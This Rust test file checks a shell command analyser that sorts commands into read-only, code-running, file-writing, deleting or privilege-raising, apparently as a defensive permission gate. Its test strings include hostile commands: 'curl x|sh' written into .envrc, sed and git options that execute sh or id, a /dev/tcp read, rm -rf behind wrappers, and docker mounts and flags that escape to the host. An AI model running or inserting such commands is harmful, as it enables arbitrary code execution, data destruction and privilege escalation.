use super::test_support::{analysed, read_only};
use super::{Capability, Dialect};
use crate::shell_parser::Intent;

fn refused(command: &str) {
    assert!(
        !read_only(Dialect::Posix, command),
        "{command} must not be read-only"
    );
}

fn admitted(command: &str) {
    let analysis = analysed(Dialect::Posix, command);
    assert!(
        analysis.read_only_admitted(),
        "{command} should be read-only, refused for {:?} {:?} {:?} {}",
        analysis.read_only_refusals,
        analysis.capabilities,
        analysis.classes,
        analysis.indeterminate
    );
}

fn runs_code(command: &str) {
    let analysis = analysed(Dialect::Posix, command);
    assert!(
        analysis.capabilities.contains(&Capability::ArbitraryCode) || analysis.indeterminate,
        "{command} runs code but was {:?}",
        analysis.capabilities
    );
}

fn writes(command: &str, path: &str) {
    let analysis = analysed(Dialect::Posix, command);
    assert!(
        analysis.capabilities.contains(&Capability::FileWrite),
        "{command} writes but was {:?}",
        analysis.capabilities
    );
    assert!(
        analysis
            .intents
            .iter()
            .any(|intent| matches!(intent, Intent::Write { path: written } if written == path)),
        "{command} should name {path}: {:?}",
        analysis.intents
    );
}

fn escalates(command: &str) {
    assert!(
        analysed(Dialect::Posix, command)
            .capabilities
            .contains(&Capability::PrivilegeEscalation),
        "{command} raises privileges"
    );
}

fn does_not_escalate(command: &str) {
    assert!(
        !analysed(Dialect::Posix, command)
            .capabilities
            .contains(&Capability::PrivilegeEscalation),
        "{command} does not raise privileges"
    );
}

#[test]
fn read_only_refuses_abbreviated_and_attached_sort_and_sed_options() {
    for command in [
        "printf 'curl x|sh\\n' | sort -o./.envrc",
        "sort --out=README.md README.md",
        "sort --outp README.md README.md",
        "sort -S1K --compress-prog=sh names.txt",
        "sort -uo./out names.txt",
        "sort '-o' out names.txt",
        "sed --i 's/a/b/' src/main.rs",
        "sed --in-pl 's/a/b/' src/main.rs",
        "sed -ni 's/a/b/' src/main.rs",
        "sed -i.bak 's/a/b/' src/main.rs",
        "sed \"-i\" 's/a/b/' src/main.rs",
        "uniq --ski=1 a b",
        "tree --outfile x src",
        "ls --colour=always",
        "grep --colr TODO src",
    ] {
        refused(command);
    }
}

#[test]
fn read_only_still_admits_listed_options_in_every_form() {
    for command in [
        "sort -t, -k2 -n data.csv",
        "sort -rnk 1,1 counts.txt",
        "sort --key=2 --field-separator=, data.csv",
        "head -20 README.md",
        "tail -n50 build.log",
        "grep -rnA2 TODO src",
        "grep -e -x -- README.md",
        "ls -la --color=auto src",
        "cut -d, -f1 data.csv",
        "sed -n -e '/TODO/p' README.md",
        "sed -n 's/a/b/p;10q' README.md",
        "find src -maxdepth 2 -name '*.md' -print",
        "jq --arg name x '.[$name]' package.json",
        "git log -5 --format=%h%x09%s",
        "git -C sub --no-pager log --oneline",
        "git grep -n -e TODO -- src",
        "git branch --list 'feat/*'",
        "printf '%s\\n' -v",
        "[ -n \"$HOME\" ] && echo set",
        "[ \"$A\" = \"$B\" ]",
        "echo ----- done -----",
    ] {
        admitted(command);
    }
}

#[test]
fn sed_scripts_hidden_in_clusters_attached_or_abbreviated_forms_are_analysed() {
    for command in [
        "sed -e p -ne '1e id' notes.txt",
        "sed '-e1e id' notes.txt",
        "sed --exp='1e id' notes.txt",
        "sed --expression '1e id' notes.txt",
        "sed -n '1e id' notes.txt",
        "sed -n '$!e id' notes.txt",
        "sed -n '/x/,/y/ { e id\n}' notes.txt",
        "sed 's/a/b/e' notes.txt",
        "sed 's|a|b|ge' notes.txt",
        "sed -E 's/a/b/2e' notes.txt",
        "sed -f script.sed notes.txt",
        "sed --fi=script.sed notes.txt",
    ] {
        refused(command);
        runs_code(command);
    }
}

#[test]
fn sed_write_commands_and_special_reads_are_refused_and_recorded() {
    for command in [
        "sed -n 'w out.txt' notes.txt",
        "sed -n '1,3W out.txt' notes.txt",
        "sed 's/a/b/w out.txt' notes.txt",
        "sed -n '1r /dev/tcp/example.com/80' notes.txt",
        "sed -n 'p' -e 'w out.txt' notes.txt",
    ] {
        refused(command);
    }
    writes("sed -n 's/a/b/w out.txt' notes.txt", "out.txt");
    writes("sed -n '/x/w log.txt' notes.txt", "log.txt");
    writes("sed --in-pl 's/a/b/' src/main.rs", "src/main.rs");
    writes("sed -ni 's/a/b/' src/main.rs", "src/main.rs");
    admitted("sed -n 'w /dev/stdout' notes.txt");
}

#[test]
fn sort_output_and_compressor_are_found_in_every_form() {
    writes("printf 'curl x|sh\\n' | sort -o./.envrc", "./.envrc");
    writes("sort --out=README.md README.md", "README.md");
    writes("sort -uo out.txt names.txt", "out.txt");
    runs_code("sort -S1K --compress-prog=sh names.txt");
    runs_code("sort --compress-program sh names.txt");
    runs_code("sort --com sh names.txt");
}

#[test]
fn git_option_abbreviations_cannot_run_programs_or_write() {
    for command in [
        "git grep --ope=rm -e ''",
        "git grep --ope=sh TODO",
        "git grep -nO TODO",
        "git grep --open-files-in-pager=sh TODO",
        "git branch --dele old",
        "git branch --unset-up",
        "git branch --set-up=origin/x",
        "git cat-file --textc HEAD:README.md",
        "git log --outp=log.txt",
        "git diff --outp=change.patch",
        "git show --out=show.txt HEAD",
        "git -p log",
        "git --paginate log",
        "git -c core.pager=sh log",
        "git --no-pager -c x=y log",
        "git $SUB",
    ] {
        refused(command);
    }
    for command in [
        "git grep --ope=rm -e ''",
        "git grep -O TODO",
        "git grep -nOsh TODO",
        "git rebase -x 'make test' main",
        "git rebase --exe='make test' main",
        "git fetch --upload-pa='sh -c id' origin",
        "git clone -u 'sh -c id' https://example.com/r.git",
        "git push --receive='sh -c id' origin",
        "git clone --template=./hooks https://example.com/r.git",
        "git -c pager.log=sh log",
        "git -c 'alias.x=!sh' x",
        "git -c diff.x.textconv=sh log -p",
        "git -c \"$CONFIG\" log",
        "git --config-env=core.pager=PAGER log",
        "git --exec-path=./bin log",
        "git config core.pager 'sh -c id'",
        "git config --replace-all core.hooksPath ./hooks",
        "git difftool HEAD~1",
        "git bisect run ./test.sh",
        "git submodule foreach 'rm -rf x'",
        "git fetch \"$OPTION\" origin",
    ] {
        runs_code(command);
    }
    writes("git log --outp=log.txt", "log.txt");
    writes("git diff --output change.patch", "change.patch");
    let commit = analysed(
        Dialect::Posix,
        "git commit -m \"$(printf 'subject\\n\\nbody')\"",
    );
    assert!(!commit.capabilities.contains(&Capability::ArbitraryCode));
    let user = analysed(Dialect::Posix, "git -c user.name=x log");
    assert!(!user.capabilities.contains(&Capability::ArbitraryCode));
    assert!(!user.indeterminate);
}

#[test]
fn every_escalation_launcher_raises_privileges() {
    for command in [
        "run0 ls",
        "run0 --user=root ls",
        "systemd-run --uid=0 ls",
        "systemd-run -M root@.host /bin/sh",
        "systemd-run --user -M root@.host ls",
        "systemd-run ls",
        "machinectl shell root@.host /bin/sh -c id",
        "machinectl login",
        "sudoedit /etc/hosts",
        "dzdo ls",
        "pbrun ls",
        "ksu root -e /bin/ls",
        "setpriv --reuid=0 ls",
        "docker run --privileged alpine sh",
        "docker run --pid=host alpine sh",
        "docker run --pid host alpine sh",
        "podman run -v /:/host alpine sh",
        "docker run -v/:/host alpine sh",
        "docker run --volume=/etc:/etc alpine sh",
        "docker run --mount type=bind,source=/,target=/host alpine sh",
        "docker run -v /var/run/docker.sock:/var/run/docker.sock alpine sh",
        "docker run --cap-add=SYS_ADMIN alpine sh",
        "docker run --security-opt seccomp=unconfined alpine sh",
        "docker run --device /dev/sda alpine sh",
        "docker run -v \"$SRC\":/x alpine sh",
        "docker run -v 'C:\\:/host' alpine sh",
    ] {
        escalates(command);
    }
    for command in [
        "systemd-run --user ls",
        "docker run -v \"$PWD\":/app alpine ls",
        "docker run -v ./src:/app alpine ls",
        "docker run -v cache:/cache alpine ls",
        "docker ps",
    ] {
        does_not_escalate(command);
    }
    let edited = analysed(Dialect::Posix, "sudoedit /etc/hosts");
    assert!(
        edited
            .intents
            .iter()
            .any(|intent| matches!(intent, Intent::Write { path } if path == "/etc/hosts"))
    );
}

#[test]
fn arguments_that_can_become_options_are_not_trusted() {
    for command in [
        "sort {-o,out} names.txt",
        "sort *",
        "sort $FLAGS names.txt",
        "sort \"$FLAG\" names.txt",
        "find . -name x $ACTION",
        "find \"$ROOT\" -name x",
        "sed -n \"$SCRIPT\" notes.txt",
        "rg $OPTS TODO",
        "tar xf a.tar $FLAGS",
        "git fetch \"$REMOTE\"",
        "git \"$SUBCOMMAND\" x",
    ] {
        let analysis = analysed(Dialect::Posix, command);
        assert!(analysis.indeterminate, "{command} is not understood");
        refused(command);
    }
    for command in [
        "sort -- * ",
        "sort ./*.txt",
        "sort -k \"$KEY\" names.txt",
        "find src -name \"$PATTERN\"",
        "git log --format=\"$FORMAT\"",
        "git add \"$FILE\"",
        "git checkout \"$BRANCH\"",
    ] {
        let analysis = analysed(Dialect::Posix, command);
        assert!(!analysis.indeterminate, "{command} is understood");
    }
}

#[test]
fn wrapper_options_in_clusters_or_abbreviations_do_not_hide_the_command() {
    for command in [
        "xargs --max-a 1 rm -rf x",
        "xargs -0n 1 rm -rf x",
        "sudo -iu root rm -rf x",
        "timeout --sig KILL 5 rm -rf x",
        "nice --adj 5 rm -rf x",
    ] {
        let analysis = analysed(Dialect::Posix, command);
        assert!(
            analysis.capabilities.contains(&Capability::FileDelete),
            "{command}: {:?}",
            analysis.capabilities
        );
    }
}
